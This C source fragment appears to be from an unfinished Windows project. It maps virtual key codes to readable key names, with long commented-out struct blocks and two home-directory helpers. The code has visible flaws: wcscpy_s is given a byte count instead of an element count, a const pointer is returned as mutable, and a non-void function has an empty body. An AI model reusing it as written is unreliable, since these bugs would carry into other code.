void initialiseVirtualKeyCodes(V* VIRTUALKEYCODES){
  //Backspace
  VIRTUALKEYCODES->_VK_BACK_.hexaDecimalKeyCode = 0x08;
  wcscpy_s(VIRTUALKEYCODES->_VK_BACK_.keyString,
           sizeof(VIRTUALKEYCODES->_VK_BACK_.keyString), L"Backspace key");

  VIRTUALKEYCODES->_VK_TAB_.hexaDecimalKeyCode = 0x09;
  wcscpy_s(VIRTUALKEYCODES->_VK_TAB_.keyString,
           sizeof(VIRTUALKEYCODES->_VK_TAB_.keyString), L"Tab key");

  VIRTUALKEYCODES->_VK_CLEAR_.hexaDecimalKeyCode = 0x0C;
  wcscpy_s(VIRTUALKEYCODES->_VK_CLEAR_.keyString,
           sizeof(VIRTUALKEYCODES->_VK_CLEAR_.keyString), L"Clear key");

 /* struct _VK_RETURN {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_RETURN_;

  struct _VK_SHIFT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_SHIFT_;

  struct _VK_CONTROL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_CONTROL_;

  struct _VK_MENU {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_MENU_;

  struct _VK_PAUSE {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_PAUSE_;

  struct _VK_CAPITAL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_CAPITAL_;

  struct _VK_KANA {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_KANA_;

  struct _VK_HANGUL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_HANGUL_;

  struct _VK_IME_ON {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_IME_ON_;

  struct _VK_JUNJA {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_JUNJA_;

  struct _VK_FINAL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_FINAL_;

  struct _VK_HANJA {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_HANJA_;

  struct _VK_KANJI {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_KANJI_;

  struct _VK_IME_OFF {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_IME_OFF_;

  struct _VK_ESCAPE {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  } _VK_ESCAPE_;

  struct _VK_CONVERT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_CONVERT_;

  struct _VK_NONCONVERT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NONCONVERT_;

  struct _VK_ACCEPT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_ACCEPT_;

  struct _VK_MODECHANGE {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  } _VK_MODECHANGE_;*/

  VIRTUALKEYCODES->_VK_SPACE_.hexaDecimalKeyCode = 0x20;
  wcscpy_s(VIRTUALKEYCODES->_VK_SPACE_.keyString,
           sizeof(VIRTUALKEYCODES->_VK_SPACE_.keyString), L"Spacebar key");

  /*struct _VK_NEXT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  } _VK_NEXT_;

  struct _VK_END {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  } _VK_END_;

  struct _VK_HOME {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  } _VK_HOME_;*/

  VIRTUALKEYCODES->_VK_LEFT_.hexaDecimalKeyCode = 0x25;
  wcscpy_s(VIRTUALKEYCODES->_VK_LEFT_.keyString,
           sizeof(VIRTUALKEYCODES->_VK_LEFT_.keyString),
           L"Left arrow key");

  VIRTUALKEYCODES->_VK_UP_.hexaDecimalKeyCode = 0x26;
  wcscpy_s(VIRTUALKEYCODES->_VK_UP_.keyString,
           sizeof(VIRTUALKEYCODES->_VK_UP_.keyString), L"Up arrow key");

  VIRTUALKEYCODES->_VK_RIGHT_.hexaDecimalKeyCode = 0x27;
  wcscpy_s(VIRTUALKEYCODES->_VK_RIGHT_.keyString,
           sizeof(VIRTUALKEYCODES->_VK_RIGHT_.keyString), L"Right arrow key");

  VIRTUALKEYCODES->_VK_DOWN_.hexaDecimalKeyCode = 0x28;
  wcscpy_s(VIRTUALKEYCODES->_VK_DOWN_.keyString,
           sizeof(VIRTUALKEYCODES->_VK_DOWN_.keyString), L"Down arrow key");


  /*struct _VK_SELECT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_SELECT_;

  struct _VK_PRINT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_PRINT_;

  struct _VK_EXECUTE {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_EXECUTE_;

  struct _VK_SNAPSHOT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_SNAPSHOT_;

  struct _VK_INSERT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_INSERT_;

  struct _VK_DELETE {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_DELETE_;

  struct _VK_HELP {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_HELP_;*/

  VIRTUALKEYCODES->_0_.hexaDecimalKeyCode = 0x30;
  wcscpy_s(VIRTUALKEYCODES->_0_.keyString,
           sizeof(VIRTUALKEYCODES->_0_.keyString),
           L"0 key");

  VIRTUALKEYCODES->_1_.hexaDecimalKeyCode = 0x31;
  wcscpy_s(VIRTUALKEYCODES->_1_.keyString,
           sizeof(VIRTUALKEYCODES->_1_.keyString),
           L"1 key");

  VIRTUALKEYCODES->_2_.hexaDecimalKeyCode = 0x32;
  wcscpy_s(VIRTUALKEYCODES->_2_.keyString,
           sizeof(VIRTUALKEYCODES->_2_.keyString),
           L"2 key");

  VIRTUALKEYCODES->_3_.hexaDecimalKeyCode = 0x33;
  wcscpy_s(VIRTUALKEYCODES->_3_.keyString,
           sizeof(VIRTUALKEYCODES->_3_.keyString),
           L"3 key");

  VIRTUALKEYCODES->_4_.hexaDecimalKeyCode = 0x34;
  wcscpy_s(VIRTUALKEYCODES->_4_.keyString,
           sizeof(VIRTUALKEYCODES->_4_.keyString),
           L"4 key");

  VIRTUALKEYCODES->_5_.hexaDecimalKeyCode = 0x35;
  wcscpy_s(VIRTUALKEYCODES->_5_.keyString,
           sizeof(VIRTUALKEYCODES->_5_.keyString),
           L"5 key");

  VIRTUALKEYCODES->_6_.hexaDecimalKeyCode = 0x36;
  wcscpy_s(VIRTUALKEYCODES->_6_.keyString,
           sizeof(VIRTUALKEYCODES->_6_.keyString),
           L"6 key");

  VIRTUALKEYCODES->_7_.hexaDecimalKeyCode = 0x37;
  wcscpy_s(VIRTUALKEYCODES->_7_.keyString,
           sizeof(VIRTUALKEYCODES->_7_.keyString),
           L"7 key");

  VIRTUALKEYCODES->_8_.hexaDecimalKeyCode = 0x38;
  wcscpy_s(VIRTUALKEYCODES->_8_.keyString,
           sizeof(VIRTUALKEYCODES->_8_.keyString),
           L"8 key");

  VIRTUALKEYCODES->_9_.hexaDecimalKeyCode = 0x39;
  wcscpy_s(VIRTUALKEYCODES->_9_.keyString,
           sizeof(VIRTUALKEYCODES->_9_.keyString),
           L"9 key");

  VIRTUALKEYCODES->A_.hexaDecimalKeyCode = 0x41;
  wcscpy_s(VIRTUALKEYCODES->A_.keyString, sizeof(VIRTUALKEYCODES->A_.keyString),
           L"A key");

  VIRTUALKEYCODES->B_.hexaDecimalKeyCode = 0x42;
  wcscpy_s(VIRTUALKEYCODES->B_.keyString, sizeof(VIRTUALKEYCODES->B_.keyString),
           L"B key");

  VIRTUALKEYCODES->C_.hexaDecimalKeyCode = 0x43;
  wcscpy_s(VIRTUALKEYCODES->C_.keyString, sizeof(VIRTUALKEYCODES->C_.keyString),
           L"C key");

  /*struct D {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }D_;

  struct E {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }E_;

  struct F {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }F_;

  struct G {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }G_;

  struct H {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }H_;

  struct I {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }I_;

  struct J {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }J_;

  struct K {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }K_;

  struct L {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }L_;

  struct M {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }M_;

  struct N {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }N_;

  struct O {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }O_;

  struct P {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }P_;

  struct Q {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }Q_;

  struct R {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }R_;

  struct S {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }S_;

  struct T {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }T_;

  struct U {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }U_;

  struct V {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }V_;

  struct W {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }W_;

  struct X {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }X_;

  struct Y {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }Y_;

  struct Z {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }Z_;

  struct _VK_LWIN {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_LWIN_;

  struct _VK_RWIN {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_RWIN_;

  struct _VK_APPS {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_APPS_;

  struct _VK_SLEEP {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_SLEEP_;

  struct _VK_NUMPAD0 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD0_;

  struct _VK_NUMPAD1 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD1_;

  struct _VK_NUMPAD2 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD2_;

  struct _VK_NUMPAD3 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD3_;

  struct _VK_NUMPAD4 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD4_;

  struct _VK_NUMPAD5 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD5_;

  struct _VK_NUMPAD6 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD6_;

  struct _VK_NUMPAD7 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD7_;

  struct _VK_NUMPAD8 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD8_;

  struct _VK_NUMPAD9 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMPAD9_;

  struct _VK_MULTIPLY {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_MULTIPLY_;

  struct _VK_ADD {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_ADD_;

  struct _VK_SEPARATOR {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_SEPARATOR_;

  struct _VK_SUBTRACT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_SUBTRACT_;

  struct _VK_DECIMAL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_DECIMAL_;*/

  /*struct _VK_DIVIDE {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_DIVIDE_;

  struct _VK_F1 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F1_;

  struct _VK_F2 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F2_;

  struct _VK_F3 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F3_;

  struct _VK_F4 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F4_;

  struct _VK_F5 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F5_;

  struct _VK_F6 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F6_;

  struct _VK_F7 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F7_;

  struct _VK_F8 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F8_;

  struct _VK_F9 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F9_;

  struct _VK_F10 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F10_;

  struct _VK_F11 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F11_;

  struct _VK_F12 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F12_;

  struct _VK_F13 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F13_;

  struct _VK_F14 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F14_;

  struct _VK_F15 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F15_;
  
  struct _VK_F16 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F16_;

  struct _VK_F17 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F17_;

  struct _VK_F18 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F18_;

  struct _VK_F19 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F19_;

  struct _VK_F20 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F20_;

  struct _VK_F21 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F21_;

  struct _VK_F22 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F22_;

  struct _VK_F23 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F23_;

  struct _VK_F24 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_F24_;

  struct _VK_NUMLOCK {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_NUMLOCK_;

  struct _VK_SCROLL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_SCROLL_;

  struct _VK_LSHIFT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_LSHIFT_;

  struct _VK_RSHIFT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_RSHIFT_;

  struct _VK_LCONTROL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_LCONTROL_;

  struct _VK_RCONTROL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_RCONTROL_;

  struct _VK_LMENU {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_LMENU_;

  struct _VK_RMENU {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_RMENU_;

  struct _VK_BROWSER_BACK {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_BROWSER_BACK_;

  struct _VK_BROWSER_FORWARD {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_BROWSER_FORWARD_;

  struct _VK_BROWSER_REFRESH {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_BROWSER_REFRESH_;

  struct _VK_BROWSER_STOP {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_BROWSER_STOP_;

  struct _VK_BROWSER_SEARCH {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_BROWSER_SEARCH_;

  struct _VK_BROWSER_FAVORITES {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_BROWSER_FAVORITES_;

  struct _VK_BROWSER_HOME {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_BROWSER_HOME_;
  
  struct _VK_VOLUME_MUTE {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_VOLUME_MUTE_;

  struct _VK_VOLUME_DOWN {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_VOLUME_DOWN_;

  struct _VK_VOLUME_UP {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_VOLUME_UP_;

  struct _VK_MEDIA_NEXT_TRACK {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_MEDIA_NEXT_TRACK_;

  struct _VK_MEDIA_PREV_TRACK {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_MEDIA_PREV_TRACK_;

  struct _VK_MEDIA_STOP {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_MEDIA_STOP_;

  struct _VK_MEDIA_PLAY_PAUSE {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_MEDIA_PLAY_PAUSE_;

  struct _VK_LAUNCH_MAIL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_LAUNCH_MAIL_;

  struct _VK_LAUNCH_MEDIA_SELECT {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_LAUNCH_MEDIA_SELECT_;

  struct _VK_LAUNCH_APP1 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_LAUNCH_APP1_;

  struct _VK_LAUNCH_APP2 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_LAUNCH_APP2_;

  struct _VK_OEM_1 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_1_;

  struct _VK_OEM_PLUS {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_PLUS_;

  struct _VK_OEM_COMMA {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_COMMA_;

  struct _VK_OEM_MINUS {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_MINUS_;

  struct _VK_OEM_PERIOD {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_PERIOD_;

  struct _VK_OEM_2 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_2_;

  struct _VK_OEM_3 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_3_;

  struct _VK_OEM_4 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_4_;

  struct _VK_OEM_5 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_5_;

  struct _VK_OEM_6 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_6_;

  struct _VK_OEM_7 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_7_;

  struct _VK_OEM_8 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_8_;

  struct _VK_PROCESSKEY {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_PROCESSKEY_;

  struct _VK_CRSEL {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_CRSEL_;

  struct _VK_EREOF {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_EREOF_;

  struct _VK_ZOOM {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_ZOOM_;

  struct _VK_PA1 {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_PA1_;

  struct _VK_OEM_CLEAR {
    DWORD hexaDecimalKeyCode;
    WCHAR keyString[BUFFERSIZE];
  }_VK_OEM_CLEAR_;*/
}

inline char* getHomeDirectory() { 
    const char* getHomeDirecotry = getenv(HOME);
  return getHomeDirecotry;
}

char* getHomeDirectoryWindowsSpecific() {

}

